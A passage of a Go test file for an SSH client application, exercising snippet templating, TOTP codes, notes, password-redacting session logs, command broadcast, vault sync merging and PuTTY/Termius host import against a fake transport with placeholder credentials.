func TestApp_Snippets_F15(t *testing.T) {
	fake := newFakeSshTransport()
	tmpVault := filepath.Join(t.TempDir(), "test_snippets.vault")
	store := vault.NewStore(vault.StoreOptions{FilePath: tmpVault})
	if err := store.Initialize(context.Background(), ""); err != nil {
		t.Fatalf("store.Initialize failed: %v", err)
	}

	var app *App
	app = NewAppWithDependencies(fake, nil, store, func(_ context.Context, eventName string, optionalData ...interface{}) {
		if eventName == "ssh:hostkey-prompt" && len(optionalData) > 0 {
			if info, ok := optionalData[0].(core.HostKeyInfo); ok {
				go func() {
					_ = app.ResolveHostKeyPrompt(info.HostPattern, info.Port, true)
				}()
			}
		}
	})

	// 1. Create identity, host, and connect
	ident := core.IdentityRecord{
		ID:         "ident-pg",
		Label:      "Postgres Admin",
		Username:   "postgres",
		AuthMethod: core.AuthPassword,
		Password:   "pgpass",
	}
	if err := app.SaveIdentity(ident); err != nil {
		t.Fatalf("SaveIdentity failed: %v", err)
	}

	host := core.HostRecord{
		ID:         "host-prod-db",
		Label:      "Production Database",
		Address:    "192.168.10.50",
		Port:       5432,
		IdentityID: "ident-pg",
		InitialDir: "/var/lib/postgresql",
	}
	if err := app.SaveHost(host); err != nil {
		t.Fatalf("SaveHost failed: %v", err)
	}

	sessID, err := app.ConnectSavedHost("host-prod-db", core.TerminalSize{Cols: 80, Rows: 24})
	if err != nil {
		t.Fatalf("ConnectSavedHost failed: %v", err)
	}
	defer app.DisconnectSession(sessID)

	// 2. Save a snippet with builtins and user variables
	snip := core.Snippet{
		ID:               "snip-pg-backup",
		Name:             "PostgreSQL Dump",
		Description:      "Dumps database to designated file with timestamps",
		Body:             "pg_dump -h {{HOST}} -p {{PORT}} -U {{USER=postgres}} -f {{DEST_FILE=/backups/db.sql}} {{DB_NAME}}",
		Tags:             []string{"database", "backup", "postgres"},
		ConfirmBeforeRun: true,
	}
	if err := app.SaveSnippet(snip); err != nil {
		t.Fatalf("SaveSnippet failed: %v", err)
	}

	// 3. List snippets and verify variables were auto-extracted
	snippets, err := app.ListSnippets()
	if err != nil {
		t.Fatalf("ListSnippets failed: %v", err)
	}
	if len(snippets) != 1 {
		t.Fatalf("expected 1 snippet, got %d", len(snippets))
	}
	if len(snippets[0].Variables) < 4 {
		t.Fatalf("expected at least 4 auto-extracted variables, got %d", len(snippets[0].Variables))
	}

	// 4. Test GetSnippetContext for active session
	ctx := app.GetSnippetContext(sessID)
	if ctx.IP != "192.168.10.50" || ctx.Port != 5432 || ctx.WorkingDir != "/var/lib/postgresql" {
		t.Errorf("unexpected snippet context: %+v", ctx)
	}

	// 5. Test ResolveSnippetTemplate
	userVals := map[string]string{
		"DB_NAME": "analytics_prod",
	}
	resolved, err := app.ResolveSnippetTemplate("snip-pg-backup", sessID, userVals)
	if err != nil {
		t.Fatalf("ResolveSnippetTemplate failed: %v", err)
	}
	expected := "pg_dump -h 192.168.10.50 -p 5432 -U postgres -f /backups/db.sql analytics_prod"
	if resolved != expected {
		t.Errorf("got resolved %q, want %q", resolved, expected)
	}

	// 6. Test ExecuteSnippet writes into session PTY
	if err := app.ExecuteSnippet(sessID, "snip-pg-backup", userVals); err != nil {
		t.Fatalf("ExecuteSnippet failed: %v", err)
	}

	// 7. Test DeleteSnippet
	if err := app.DeleteSnippet("snip-pg-backup"); err != nil {
		t.Fatalf("DeleteSnippet failed: %v", err)
	}
	snippetsAfter, _ := app.ListSnippets()
	if len(snippetsAfter) != 0 {
		t.Errorf("expected 0 snippets after delete, got %d", len(snippetsAfter))
	}
}

func TestApp_Totp_F20(t *testing.T) {
	fake := newFakeSshTransport()
	tmpVault := filepath.Join(t.TempDir(), "test_totp.vault")
	store := vault.NewStore(vault.StoreOptions{FilePath: tmpVault})
	if err := store.Initialize(context.Background(), ""); err != nil {
		t.Fatalf("store.Initialize failed: %v", err)
	}

	var app *App
	app = NewAppWithDependencies(fake, nil, store, func(_ context.Context, eventName string, optionalData ...interface{}) {
		if eventName == "ssh:hostkey-prompt" && len(optionalData) > 0 {
			if info, ok := optionalData[0].(core.HostKeyInfo); ok {
				go func() {
					_ = app.ResolveHostKeyPrompt(info.HostPattern, info.Port, true)
				}()
			}
		}
	})

	// 1. Create a host
	host := core.HostRecord{
		ID:      "host-bastion",
		Label:   "Corporate Bastion",
		Address: "10.0.0.1",
		Port:    22,
	}
	if err := app.SaveHost(host); err != nil {
		t.Fatalf("SaveHost failed: %v", err)
	}

	// 2. Save TOTP record linked to host (F-20)
	totp1 := core.TotpRecord{
		ID:        "totp-bastion",
		Label:     "secops@corp.internal",
		Issuer:    "CorpBastion",
		Secret:    "JBSWY3DPEHPK3PXP", // base32
		Algorithm: "SHA1",
		Digits:    6,
		Period:    30,
		HostID:    "host-bastion",
	}
	if err := app.SaveTotpRecord(totp1); err != nil {
		t.Fatalf("SaveTotpRecord failed: %v", err)
	}

	// 3. Parse and save another TOTP via otpauth:// URI
	parsed, err := app.ParseOTPAuthURI("otpauth://totp/GitHub:alice?secret=GEZDGNBVGY3TQOJQGEZDGNBVGY3TQOJQ&issuer=GitHub")
	if err != nil {
		t.Fatalf("ParseOTPAuthURI failed: %v", err)
	}
	if err := app.SaveTotpRecord(*parsed); err != nil {
		t.Fatalf("SaveTotpRecord from URI failed: %v", err)
	}

	// 4. List TOTP summaries (Golden Rule 2: secret is masked/not exposed)
	list, err := app.ListTotpRecords()
	if err != nil {
		t.Fatalf("ListTotpRecords failed: %v", err)
	}
	if len(list) != 2 {
		t.Fatalf("expected 2 totp records, got %d", len(list))
	}
	for _, item := range list {
		if item.Label == "" {
			t.Errorf("empty label in totp summary: %+v", item)
		}
	}

	// 5. GetTotpCode
	resp, err := app.GetTotpCode("totp-bastion")
	if err != nil {
		t.Fatalf("GetTotpCode failed: %v", err)
	}
	if len(resp.Code) != 6 {
		t.Errorf("expected 6-digit code, got %q", resp.Code)
	}
	if resp.RemainingSeconds <= 0 || resp.RemainingSeconds > 30 {
		t.Errorf("invalid remaining seconds: %d", resp.RemainingSeconds)
	}

	// 6. GetAllTotpCodes
	allCodes, err := app.GetAllTotpCodes()
	if err != nil {
		t.Fatalf("GetAllTotpCodes failed: %v", err)
	}
	if len(allCodes) != 2 {
		t.Fatalf("expected 2 codes, got %d", len(allCodes))
	}

	// 7. Test terminal 2FA prompt auto-injection (F-20)
	sessID, err := app.ConnectSavedHost("host-bastion", core.TerminalSize{Cols: 80, Rows: 24})
	if err != nil {
		t.Fatalf("ConnectSavedHost failed: %v", err)
	}
	defer app.DisconnectSession(sessID)

	// Inject with empty totpID -> auto resolves from host-bastion
	if err := app.InjectTotpCode(sessID, ""); err != nil {
		t.Fatalf("InjectTotpCode auto-resolve failed: %v", err)
	}

	// Inject with explicit totpID
	if err := app.InjectTotpCode(sessID, "totp-bastion"); err != nil {
		t.Fatalf("InjectTotpCode explicit failed: %v", err)
	}

	// 8. Delete record
	if err := app.DeleteTotpRecord("totp-bastion"); err != nil {
		t.Fatalf("DeleteTotpRecord failed: %v", err)
	}
	listAfter, _ := app.ListTotpRecords()
	if len(listAfter) != 1 {
		t.Errorf("expected 1 record after delete, got %d", len(listAfter))
	}

	// 9. Test Export & Import TOTP Tokens (F-20)
	uriExport, err := app.ExportTotpTokens("uri")
	if err != nil {
		t.Fatalf("ExportTotpTokens(uri) failed: %v", err)
	}
	if !strings.Contains(uriExport, "otpauth://totp/") {
		t.Errorf("expected otpauth:// URI in export, got: %s", uriExport)
	}

	jsonExport, err := app.ExportTotpTokens("json")
	if err != nil {
		t.Fatalf("ExportTotpTokens(json) failed: %v", err)
	}
	if !strings.Contains(jsonExport, "GitHub") {
		t.Errorf("expected GitHub in json export, got: %s", jsonExport)
	}

	// Import new tokens via multi-line URIs
	newURIs := "otpauth://totp/GitLab:admin@gitlab.corp?secret=JBSWY3DPEHPK3PXP&issuer=GitLab\n# Comment line\n\notpauth://totp/Cloudflare:alice@corp.com?secret=GEZDGNBVGY3TQOJQGEZDGNBVGY3TQOJQ&issuer=Cloudflare"
	importedCount, err := app.ImportTotpTokens(newURIs)
	if err != nil {
		t.Fatalf("ImportTotpTokens(uris) failed: %v", err)
	}
	if importedCount != 2 {
		t.Errorf("expected 2 imported tokens, got %d", importedCount)
	}

	listAfterImport, _ := app.ListTotpRecords()
	if len(listAfterImport) != 3 { // 1 existing + 2 imported
		t.Errorf("expected 3 total records after import, got %d", len(listAfterImport))
	}
}

func TestApp_Notes_F17(t *testing.T) {
	fake := newFakeSshTransport()
	tmpVault := filepath.Join(t.TempDir(), "test_notes.vault")
	store := vault.NewStore(vault.StoreOptions{FilePath: tmpVault})
	if err := store.Initialize(context.Background(), ""); err != nil {
		t.Fatalf("store.Initialize failed: %v", err)
	}

	app := NewAppWithDependencies(fake, nil, store, func(_ context.Context, _ string, _ ...interface{}) {})

	// 1. Save a host
	if err := app.SaveHost(core.HostRecord{
		ID:      "host-web",
		Label:   "Web Cluster 01",
		Address: "192.168.10.20",
		Port:    22,
	}); err != nil {
		t.Fatalf("SaveHost failed: %v", err)
	}

	// 2. Create a folder for host-web (F-17)
	folder, err := app.SaveNote(core.NotePage{
		ID:       "folder-runbooks",
		HostID:   "host-web",
		IsFolder: true,
		Title:    "Operations Runbooks",
	})
	if err != nil {
		t.Fatalf("SaveNote folder failed: %v", err)
	}
	if !folder.IsFolder || folder.Title != "Operations Runbooks" {
		t.Errorf("unexpected folder: %+v", folder)
	}

	// 3. Create a subpage inside the folder (F-17)
	subpage, err := app.SaveNote(core.NotePage{
		ID:       "note-nginx",
		HostID:   "host-web",
		ParentID: "folder-runbooks",
		IsFolder: false,
		Title:    "Nginx Reload & TLS Renewal",
		Type:     "markdown",
		Body:     "# Nginx Runbook\n\nRun `sudo systemctl reload nginx` after certbot renew.",
	})
	if err != nil {
		t.Fatalf("SaveNote subpage failed: %v", err)
	}
	if subpage.ParentID != "folder-runbooks" {
		t.Errorf("expected parent folder-runbooks, got %q", subpage.ParentID)
	}

	// 4. Create a global note
	_, err = app.SaveNote(core.NotePage{
		ID:       "note-global",
		HostID:   "",
		IsFolder: false,
		Title:    "Incident Response Contacts",
		Body:     "PagerDuty escalation policy and security team contacts.",
	})
	if err != nil {
		t.Fatalf("SaveNote global failed: %v", err)
	}

	// 5. ListNotes by scope
	allNotes, err := app.ListNotes("all")
	if err != nil || len(allNotes) != 3 {
		t.Fatalf("expected 3 total notes, got %d (err: %v)", len(allNotes), err)
	}

	hostNotes, err := app.ListNotes("host-web")
	if err != nil || len(hostNotes) != 2 {
		t.Fatalf("expected 2 host-web notes, got %d (err: %v)", len(hostNotes), err)
	}

	globalNotes, err := app.ListNotes("global")
	if err != nil || len(globalNotes) != 1 {
		t.Fatalf("expected 1 global note, got %d (err: %v)", len(globalNotes), err)
	}

	// 6. GetNote
	fetched, err := app.GetNote("note-nginx")
	if err != nil || fetched.Title != "Nginx Reload & TLS Renewal" {
		t.Fatalf("GetNote failed: %+v, err: %v", fetched, err)
	}

	// 7. SearchNotes (F-17, F-02)
	searchRes, err := app.SearchNotes("systemctl reload nginx")
	if err != nil || len(searchRes) != 1 || searchRes[0].Note.ID != "note-nginx" {
		t.Fatalf("SearchNotes failed: %+v, err: %v", searchRes, err)
	}

	// 8. Delete folder recursively deletes child subpages
	if err := app.DeleteNote("folder-runbooks"); err != nil {
		t.Fatalf("DeleteNote folder failed: %v", err)
	}
	remaining, _ := app.ListNotes("all")
	if len(remaining) != 1 || remaining[0].ID != "note-global" {
		t.Fatalf("expected only note-global remaining after recursive folder delete, got %+v", remaining)
	}
}

func TestApp_SessionLogging_F21(t *testing.T) {
	fake := newFakeSshTransport()
	tmpDir := t.TempDir()
	tmpVault := filepath.Join(tmpDir, "test_logging.vault")
	store := vault.NewStore(vault.StoreOptions{FilePath: tmpVault})
	if err := store.Initialize(context.Background(), ""); err != nil {
		t.Fatalf("store.Initialize failed: %v", err)
	}

	var app *App
	app = NewAppWithDependencies(fake, nil, store, func(_ context.Context, eventName string, optionalData ...interface{}) {
		if eventName == "ssh:hostkey-prompt" && len(optionalData) > 0 {
			if info, ok := optionalData[0].(core.HostKeyInfo); ok {
				go func() {
					_ = app.ResolveHostKeyPrompt(info.HostPattern, info.Port, true)
				}()
			}
		}
	})
	app.logMgr = core.NewSessionLogManager(filepath.Join(tmpDir, "logs"))

	// 1. Save identity with password and host with SessionLogging = true
	if err := app.SaveIdentity(core.IdentityRecord{
		ID:         "id-log",
		Label:      "Audit User",
		Username:   "auditor",
		AuthMethod: core.AuthPassword,
		Password:   "TopSecretAuditPass99!",
	}); err != nil {
		t.Fatalf("SaveIdentity failed: %v", err)
	}

	enableLog := true
	if err := app.SaveHost(core.HostRecord{
		ID:             "host-logged",
		Label:          "Audit DB Server",
		Address:        "10.20.30.40",
		Port:           22,
		IdentityID:     "id-log",
		SessionLogging: &enableLog,
	}); err != nil {
		t.Fatalf("SaveHost failed: %v", err)
	}

	// 2. ConnectSavedHost should automatically start session logging because SessionLogging is true
	sessID, err := app.ConnectSavedHost("host-logged", core.TerminalSize{Cols: 80, Rows: 24})
	if err != nil {
		t.Fatalf("ConnectSavedHost failed: %v", err)
	}

	st, err := app.GetSessionLogStatus(sessID)
	if err != nil || !st.Active || st.LogID == "" {
		t.Fatalf("expected active session log after ConnectSavedHost, got %+v (err: %v)", st, err)
	}

	// 3. Simulate output & password prompt via logMgr (and InjectSessionPassword)
	app.logMgr.WriteOutput(sessID, "auditor@db:~$ sudo -i\r\n[sudo] password for auditor: ")
	if err := app.InjectSessionPassword(sessID); err != nil {
		t.Fatalf("InjectSessionPassword failed: %v", err)
	}
	// Even if remote echoed the password before newline, it must be suppressed
	app.logMgr.WriteOutput(sessID, "TopSecretAuditPass99!\r\nroot@db:~# whoami\r\nroot\r\n")

	// 4. Stop logging and read transcript
	stoppedSt, err := app.StopSessionLogging(sessID)
	if err != nil || stoppedSt.Active {
		t.Fatalf("StopSessionLogging failed: %+v, err: %v", stoppedSt, err)
	}

	transcript, err := app.ReadSessionLog(st.LogID)
	if err != nil {
		t.Fatalf("ReadSessionLog failed: %v", err)
	}
	if !strings.Contains(transcript, "root@db:~# whoami") {
		t.Fatalf("expected whoami command in transcript, got:\n%s", transcript)
	}
	if strings.Contains(transcript, "TopSecretAuditPass99!") {
		t.Fatalf("SECURITY VIOLATION: password leaked into session transcript:\n%s", transcript)
	}

	logs, err := app.ListSessionLogs()
	if err != nil || len(logs) != 1 {
		t.Fatalf("expected 1 session log record, got %d (err: %v)", len(logs), err)
	}

	if err := app.DeleteSessionLog(st.LogID); err != nil {
		t.Fatalf("DeleteSessionLog failed: %v", err)
	}
}

func TestApp_SerialSessionLoggingLabelAndPersistence_F21(t *testing.T) {
	fake := newFakeSshTransport()
	tmpDir := t.TempDir()
	logsDir := filepath.Join(tmpDir, "logs")
	tmpVault := filepath.Join(tmpDir, "test_serial_logging.vault")
	store := vault.NewStore(vault.StoreOptions{FilePath: tmpVault})
	if err := store.Initialize(context.Background(), ""); err != nil {
		t.Fatalf("store.Initialize failed: %v", err)
	}

	app := NewAppWithDependencies(fake, nil, store, nil)
	app.logMgr = core.NewSessionLogManager(logsDir)

	app.mu.Lock()
	app.registerTerminalSessionMetaLocked("serial-com4", "serial", "Serial COM4", "")
	app.mu.Unlock()

	st, err := app.StartSessionLogging("serial-com4")
	if err != nil || !st.Active {
		t.Fatalf("StartSessionLogging failed: %+v (err: %v)", st, err)
	}
	app.logMgr.WriteOutput("serial-com4", "AT+GMR\r\nESP32-C6 OK\r\n")
	if _, err := app.StopSessionLogging("serial-com4"); err != nil {
		t.Fatalf("StopSessionLogging failed: %v", err)
	}

	// Simulate app restart with a fresh SessionLogManager pointing at the same logsDir.
	app.logMgr = core.NewSessionLogManager(logsDir)
	logs, err := app.ListSessionLogs()
	if err != nil || len(logs) != 1 {
		t.Fatalf("expected 1 persisted serial log after restart, got %d (err: %v)", len(logs), err)
	}
	if logs[0].HostLabel != "Serial COM4" {
		t.Fatalf("expected readable hostLabel 'Serial COM4', got %q", logs[0].HostLabel)
	}

	transcript, err := app.ReadSessionLog(logs[0].ID)
	if err != nil {
		t.Fatalf("ReadSessionLog failed: %v", err)
	}
	if !strings.Contains(transcript, "ESP32-C6 OK") {
		t.Fatalf("expected serial output in recovered transcript, got:\n%s", transcript)
	}
}

func TestApp_BroadcastInput_F26(t *testing.T) {
	fake := newFakeSshTransport()
	tmpVault := filepath.Join(t.TempDir(), "test_broadcast.vault")
	store := vault.NewStore(vault.StoreOptions{FilePath: tmpVault})
	if err := store.Initialize(context.Background(), ""); err != nil {
		t.Fatalf("store.Initialize failed: %v", err)
	}

	var app *App
	app = NewAppWithDependencies(fake, nil, store, func(_ context.Context, eventName string, optionalData ...interface{}) {
		if eventName == "ssh:hostkey-prompt" && len(optionalData) > 0 {
			if info, ok := optionalData[0].(core.HostKeyInfo); ok {
				go func() {
					_ = app.ResolveHostKeyPrompt(info.HostPattern, info.Port, true)
				}()
			}
		}
	})

	sessID1, err := app.ConnectSSH(core.ConnectRequest{
		Address:  "10.0.0.1",
		Port:     22,
		Username: "node1",
		Password: "pw1",
		Size:     core.TerminalSize{Cols: 80, Rows: 24},
	})
	if err != nil {
		t.Fatalf("ConnectSSH 1 failed: %v", err)
	}

	sessID2, err := app.ConnectSSH(core.ConnectRequest{
		Address:  "10.0.0.2",
		Port:     22,
		Username: "node2",
		Password: "pw2",
		Size:     core.TerminalSize{Cols: 80, Rows: 24},
	})
	if err != nil {
		t.Fatalf("ConnectSSH 2 failed: %v", err)
	}

	// Broadcast command to both sessions simultaneously
	cmd := "sudo systemctl restart nginx\n"
	if err := app.BroadcastInput([]string{sessID1, sessID2}, cmd); err != nil {
		t.Fatalf("BroadcastInput failed: %v", err)
	}

	// Verify broadcast command was delivered to stdin
	if !strings.Contains(fake.stdinBuf.String(), cmd) {
		t.Fatalf("expected broadcast command %q in stdin, got %q", cmd, fake.stdinBuf.String())
	}
}

func TestApp_WorkspacePersistence_F27(t *testing.T) {
	app := NewApp()
	tmpDir := t.TempDir()
	wsPath := filepath.Join(tmpDir, "test_ws.json")
	app.SetWorkspaceStore(data.NewWorkspaceStore(wsPath))

	// Initial load should be empty
	initial, err := app.LoadWorkspace()
	if err != nil {
		t.Fatalf("LoadWorkspace on initial state failed: %v", err)
	}
	if !initial.AutoRestore {
		t.Errorf("expected default AutoRestore true, got false")
	}

	// Save workspace
	state := core.WorkspaceState{
		Version:     1,
		ActiveTabID: "tab-restore-1",
		AutoRestore: true,
		Tabs: []core.TabItem{
			{
				ID:           "tab-restore-1",
				Title:        "Production DB",
				HostID:       "host-db-prod",
				ActivePaneID: "pane-restore-1",
				RootNode: &core.WorkspaceNode{
					Type:      core.NodeTypePane,
					ID:        "pane-restore-1",
					HostID:    "host-db-prod",
					Title:     "Production DB",
					PaneType:  "terminal",
				},
			},
		},
	}

	if err := app.SaveWorkspace(state); err != nil {
		t.Fatalf("SaveWorkspace failed: %v", err)
	}

	// Load and verify
	loaded, err := app.LoadWorkspace()
	if err != nil {
		t.Fatalf("LoadWorkspace failed: %v", err)
	}
	if loaded.ActiveTabID != "tab-restore-1" {
		t.Errorf("expected activeTabId tab-restore-1, got %s", loaded.ActiveTabID)
	}
	if len(loaded.Tabs) != 1 || loaded.Tabs[0].HostID != "host-db-prod" {
		t.Errorf("unexpected loaded tabs: %+v", loaded.Tabs)
	}

	// Clear and verify
	if err := app.ClearWorkspace(); err != nil {
		t.Fatalf("ClearWorkspace failed: %v", err)
	}
	cleared, err := app.LoadWorkspace()
	if err != nil {
		t.Fatalf("LoadWorkspace after clear failed: %v", err)
	}
	if len(cleared.Tabs) != 0 {
		t.Errorf("expected 0 tabs after clear, got %d", len(cleared.Tabs))
	}
}

func TestApp_RemoteEditOperations_F28(t *testing.T) {
	fake := newFakeSshTransport()
	var app *App
	events := make([]string, 0)
	var mu sync.Mutex
	app = NewAppWithTransport(fake, nil, func(_ context.Context, eventName string, optionalData ...interface{}) {
		mu.Lock()
		events = append(events, eventName)
		mu.Unlock()
		if eventName == "ssh:hostkey-prompt" && len(optionalData) > 0 {
			if info, ok := optionalData[0].(core.HostKeyInfo); ok {
				go func() {
					_ = app.ResolveHostKeyPrompt(info.HostPattern, info.Port, true)
				}()
			}
		}
	})

	sessID, err := app.ConnectSSH(core.ConnectRequest{
		Address:  "127.0.0.1",
		Port:     22,
		Username: "user",
		Password: "password",
	})
	if err != nil {
		t.Fatalf("ConnectSSH failed: %v", err)
	}
	defer app.DisconnectSession(sessID)

	// 1. Start remote edit
	remotePath := "/etc/nginx/nginx.conf"
	sess, err := app.StartRemoteEdit(sessID, remotePath)
	if err != nil {
		t.Fatalf("StartRemoteEdit failed: %v", err)
	}
	if sess.RemotePath != remotePath {
		t.Errorf("expected remotePath %q, got %q", remotePath, sess.RemotePath)
	}
	if sess.Status != core.RemoteEditStatusActive {
		t.Errorf("expected status active, got %q", sess.Status)
	}

	// 2. Read local staged content
	content, err := app.GetRemoteEditContent(sess.ID)
	if err != nil {
		t.Fatalf("GetRemoteEditContent failed: %v", err)
	}
	if content != "sample remote file content" {
		t.Errorf("unexpected content %q", content)
	}

	// 3. Check active edit sessions
	activeList := app.ListActiveRemoteEdits()
	if len(activeList) != 1 || activeList[0].ID != sess.ID {
		t.Errorf("unexpected active edits list: %+v", activeList)
	}

	// 4. Check conflict (should be false since remote unchanged)
	conflict, err := app.CheckRemoteConflict(sess.ID)
	if err != nil {
		t.Fatalf("CheckRemoteConflict failed: %v", err)
	}
	if conflict.HasConflict {
		t.Errorf("expected no conflict initially, got %+v", conflict)
	}

	// 5. Save remote content
	newContent := "updated remote content in app test"
	res, err := app.SaveRemoteEditContent(sess.ID, newContent, false)
	if err != nil {
		t.Fatalf("SaveRemoteEditContent failed: %v", err)
	}
	if !res.Success || res.Conflict {
		t.Errorf("expected successful save, got %+v", res)
	}

	// 6. Close remote edit
	if err := app.CloseRemoteEdit(sess.ID); err != nil {
		t.Fatalf("CloseRemoteEdit failed: %v", err)
	}
	if len(app.ListActiveRemoteEdits()) != 0 {
		t.Errorf("expected 0 active edits after close, got %d", len(app.ListActiveRemoteEdits()))
	}
}

func TestApp_VaultSyncAndMerge_F29(t *testing.T) {
	tempDir := t.TempDir()
	vaultPath := filepath.Join(tempDir, "primary.vault")

	store := vault.NewStore(vault.StoreOptions{FilePath: vaultPath})
	if err := store.Initialize(context.Background(), ""); err != nil {
		t.Fatalf("store.Initialize failed: %v", err)
	}

	app := NewAppWithDependencies(newFakeSshTransport(), nil, store, func(_ context.Context, _ string, _ ...interface{}) {})

	// 1. Verify initial sync info
	info, err := app.GetVaultSyncInfo()
	if err != nil {
		t.Fatalf("GetVaultSyncInfo failed: %v", err)
	}
	if info.FilePath != vaultPath {
		t.Errorf("expected filePath %q, got %q", vaultPath, info.FilePath)
	}
	if info.Status != core.VaultSyncStatusSynced {
		t.Errorf("expected synced status, got %q", info.Status)
	}

	// 2. Add local host
	if err := app.SaveHost(core.HostRecord{
		ID:      "host-local",
		Label:   "Local Host",
		Address: "10.0.0.1",
		Port:    22,
	}); err != nil {
		t.Fatalf("SaveHost failed: %v", err)
	}

	// 3. Test relocation to a custom Google Drive / Syncthing folder
	newVaultPath := filepath.Join(tempDir, "synced", "doubleagent.vault")
	if err := app.RelocateVaultFile(newVaultPath, true); err != nil {
		t.Fatalf("RelocateVaultFile failed: %v", err)
	}
	newInfo, err := app.GetVaultSyncInfo()
	if err != nil {
		t.Fatalf("GetVaultSyncInfo after relocation failed: %v", err)
	}
	if newInfo.FilePath != newVaultPath {
		t.Errorf("expected relocated path %q, got %q", newVaultPath, newInfo.FilePath)
	}

	// 4. Create an external vault with a new host and a conflicting host
	extVaultPath := filepath.Join(tempDir, "synced", "doubleagent.sync-conflict-20261110-XYZ.vault")
	extStore := vault.NewStore(vault.StoreOptions{FilePath: extVaultPath})
	if err := extStore.Initialize(context.Background(), ""); err != nil {
		t.Fatalf("extStore.Initialize failed: %v", err)
	}
	// Add an identical, a brand new host, and a conflicting host
	_ = extStore.SavePayload(context.Background(), core.VaultPayload{
		Hosts: []core.HostRecord{
			{ID: "host-local", Label: "Local Host Conflicted on Laptop", Address: "10.0.0.99", Port: 2222},
			{ID: "host-remote-new", Label: "Remote Added Host", Address: "10.0.0.50", Port: 22},
		},
	})

	// 5. Scan for conflict files
	detectedConflicts, err := app.ScanSyncConflictFiles()
	if err != nil {
		t.Fatalf("ScanSyncConflictFiles failed: %v", err)
	}
	if len(detectedConflicts) != 1 {
		t.Errorf("expected 1 detected conflict file, got %d: %v", len(detectedConflicts), detectedConflicts)
	}

	// 6. Merge external vault file
	report, err := app.MergeExternalVaultFile(extVaultPath, "")
	if err != nil {
		t.Fatalf("MergeExternalVaultFile failed: %v", err)
	}
	if !report.HasConflicts {
		t.Fatal("expected conflict on host-local, but none reported")
	}
	if len(report.Conflicts) != 1 || report.Conflicts[0].ID != "host-local" {
		t.Fatalf("unexpected conflicts list: %+v", report.Conflicts)
	}
	if report.AutoMerged != 1 {
		t.Errorf("expected 1 auto-merged item (host-remote-new), got %d", report.AutoMerged)
	}

	// 7. Resolve conflict: choose "both" so we keep both local and remote-synced
	resolutions := map[string]string{
		"host-local": string(core.ResolutionKeepBoth),
	}
	if err := app.ResolveVaultConflicts(resolutions, true); err != nil {
		t.Fatalf("ResolveVaultConflicts failed: %v", err)
	}

	// Verify the final vault has: host-local, host-local-synced, and host-remote-new
	summary, err := app.GetVaultSummary()
	if err != nil {
		t.Fatalf("GetVaultSummary failed: %v", err)
	}
	if len(summary.Hosts) != 3 {
		t.Errorf("expected 3 hosts after resolution, got %d: %+v", len(summary.Hosts), summary.Hosts)
	}

	// Verify external conflict file was cleaned up
	if _, err := os.Stat(extVaultPath); !os.IsNotExist(err) {
		t.Errorf("expected external conflict file to be deleted, but still exists")
	}
}

func TestApp_ImportPuTTYAndTermius_F30(t *testing.T) {
	tempDir := t.TempDir()
	vaultPath := filepath.Join(tempDir, "doubleagent.vault")
	store := vault.NewStore(vault.StoreOptions{FilePath: vaultPath})
	if err := store.Initialize(context.Background(), ""); err != nil {
		t.Fatalf("store.Initialize failed: %v", err)
	}

	app := NewAppWithDependencies(newFakeSshTransport(), nil, store, func(_ context.Context, _ string, _ ...interface{}) {})

	// 1. Initialize vault with 1 preexisting host
	err := app.SaveHost(core.HostRecord{
		ID:      "host-existing",
		Label:   "Existing Host",
		Address: "192.168.1.10",
		Port:    22,
	})
	if err != nil {
		t.Fatalf("SaveHost failed: %v", err)
	}

	// 2. Parse PuTTY .reg content
	sampleReg := `Windows Registry Editor Version 5.00

[HKEY_CURRENT_USER\Software\SimonTatham\PuTTY\Sessions\Existing%20Host]
"HostName"="192.168.1.10"
"PortNumber"=dword:00000016
"UserName"="ubuntu"

[HKEY_CURRENT_USER\Software\SimonTatham\PuTTY\Sessions\PuTTY%20Web]
"HostName"="10.20.30.40"
"PortNumber"=dword:000008ae
"UserName"="deploy"
"PortForwardings"="L8080=localhost:80"
`

	puttyRes, err := app.ParsePuTTYRegContent(sampleReg)
	if err != nil {
		t.Fatalf("ParsePuTTYRegContent failed: %v", err)
	}
	if puttyRes.TotalFound != 2 {
		t.Fatalf("expected 2 hosts, got %d", puttyRes.TotalFound)
	}
	if !puttyRes.Hosts[0].AlreadyExist {
		t.Errorf("expected first host (192.168.1.10) to be flagged AlreadyExist")
	}
	if puttyRes.Hosts[1].AlreadyExist {
		t.Errorf("expected second host to NOT be AlreadyExist")
	}
	if puttyRes.Hosts[1].Port != 2222 {
		t.Errorf("expected port 2222, got %d", puttyRes.Hosts[1].Port)
	}

	// 3. Execute import of the PuTTY host
	importRes, err := app.ExecuteImport(core.ImportExecuteOptions{
		SelectedHosts: []core.ImportedHostEntry{puttyRes.Hosts[1]},
		DefaultGroup:  "PuTTY Imports",
		ImportKeys:    false,
	})
	if err != nil {
		t.Fatalf("ExecuteImport failed: %v", err)
	}
	if importRes.HostsImported != 1 || importRes.GroupsCreated != 1 || importRes.TunnelsConfigured != 1 {
		t.Errorf("unexpected import result: %+v", importRes)
	}

	// 4. Parse Termius JSON content
	termiusJSON := `{
  "groups": [{"id": "g-cloud", "label": "Cloud Nodes"}],
  "hosts": [
    {
      "label": "Termius Node 1",
      "address": "172.16.0.5",
      "port": 2202,
      "username": "sysadmin",
      "group_id": "g-cloud",
      "tags": ["termius", "cloud"]
    }
  ]
}`
	termiusRes, err := app.ParseTermiusContent(termiusJSON)
	if err != nil {
		t.Fatalf("ParseTermiusContent failed: %v", err)
	}
	if termiusRes.TotalFound != 1 {
		t.Fatalf("expected 1 termius host, got %d", termiusRes.TotalFound)
	}
	if termiusRes.Hosts[0].Group != "Cloud Nodes" {
		t.Errorf("expected group 'Cloud Nodes', got %q", termiusRes.Hosts[0].Group)
	}

	// 5. Execute import of Termius host
	importRes2, err := app.ExecuteImport(core.ImportExecuteOptions{
		SelectedHosts: termiusRes.Hosts,
		ImportKeys:    false,
	})
	if err != nil {
		t.Fatalf("ExecuteImport termius failed: %v", err)
	}
	if importRes2.HostsImported != 1 || importRes2.GroupsCreated != 1 {
		t.Errorf("unexpected import result 2: %+v", importRes2)
	}

	// 6. Verify final vault state
	summary, err := app.GetVaultSummary()
	if err != nil {
		t.Fatalf("GetVaultSummary failed: %v", err)
	}
	// Total hosts: 1 existing + 1 putty + 1 termius = 3
	if len(summary.Hosts) != 3 {
		t.Errorf("expected 3 total hosts, got %d", len(summary.Hosts))
	}
	// Groups: PuTTY Imports + Cloud Nodes = 2
	if len(summary.Groups) != 2 {
		t.Errorf("expected 2 groups, got %d", len(summary.Groups))
	}

	// Forward rules: 1 from PuTTY
	rules, err := app.ListForwardRules()
	if err != nil {
		t.Fatalf("ListForwardRules failed: %v", err)
	}
